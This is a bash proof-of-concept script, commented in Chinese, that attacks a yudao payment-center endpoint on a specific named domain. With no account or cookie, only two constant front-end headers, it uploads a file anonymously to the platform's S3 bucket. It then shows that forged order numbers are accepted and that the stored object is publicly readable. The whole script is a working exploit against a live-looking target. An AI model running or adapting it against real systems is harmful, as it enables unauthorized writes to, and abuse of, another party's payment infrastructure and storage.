#!/usr/bin/env bash
# yudao 支付中心 /pay-api/pay/update-qrcode 匿名 multipart 图片上传 → 平台自有 S3 桶公网可读
# 零账号 / 零 Cookie / 零签名；只需前端常量头 welcome + user-type
# 本机有系统代理时必须直连（curl --noproxy '*' / requests trust_env=False），否则 multipart 会被改写造成假阴性
set -u
PAY=${PAY:-https://pay.tvtmvfpt.xyz}      # 目标收银支付域
WELCOME=${WELCOME:-welcome-pay}            # 取自目标 app.js: grep welcome
UT=${UT:-98}                               # 取自目标 app.js: grep user-type
ORDER=${ORDER:-S2123015959865331799}       # 任意伪造单号即可（不校验存在性/归属）

# ---- 0) 最小合法 PNG（70B 1x1）
printf 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8DwHwAFAAH/q842iQAAAABJRU5ErkJggg==' | base64 -d > qa.png
ls -l qa.png && md5sum qa.png

# ---- 1) 主判据：匿名 multipart 上传（JSON body 会回 code 500 系统异常，属另一分支）
echo "=== upload (PUT multipart) ==="
RESP=$(curl -sk --noproxy '*' -X PUT "$PAY/pay-api/pay/update-qrcode" \
  -H "welcome: $WELCOME" \
  -H "user-type: $UT" \
  -H 'User-Agent: Mozilla/5.0' \
  -F "orderNo=$ORDER" \
  -F "qrcodeFile=@qa.png;type=image/png")
echo "$RESP"
# 期望: {"code":0,"data":"https://<bucket>.s3.<region>.amazonaws.com/20261119/<id>/<sha256>.png","msg":""}

URL=$(printf '%s' "$RESP" | sed -n 's/.*"data":"\([^"]*\)".*/\1/p')
echo "=== returned object: $URL"

# ---- 2) 判据：换伪造单号再打一次，仍 code 0 → orderNo 不参与校验
echo "=== same call with another bogus orderNo ==="
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' -X PUT "$PAY/pay-api/pay/update-qrcode" \
  -H "welcome: $WELCOME" -H "user-type: $UT" \
  -F "orderNo=S9$(date +%s)000000000" \
  -F "qrcodeFile=@qa.png;type=image/png"

# ---- 3) 回读闭环：对象无需任何凭据即可读，且内容与上传一致
echo "=== public readback ==="
curl -sk --noproxy '*' -o s3_get.bin -w '%{http_code} %{size_download} %{content_type}\n' "$URL"
md5sum s3_get.bin qa.png    # 两个 md5 必须一致
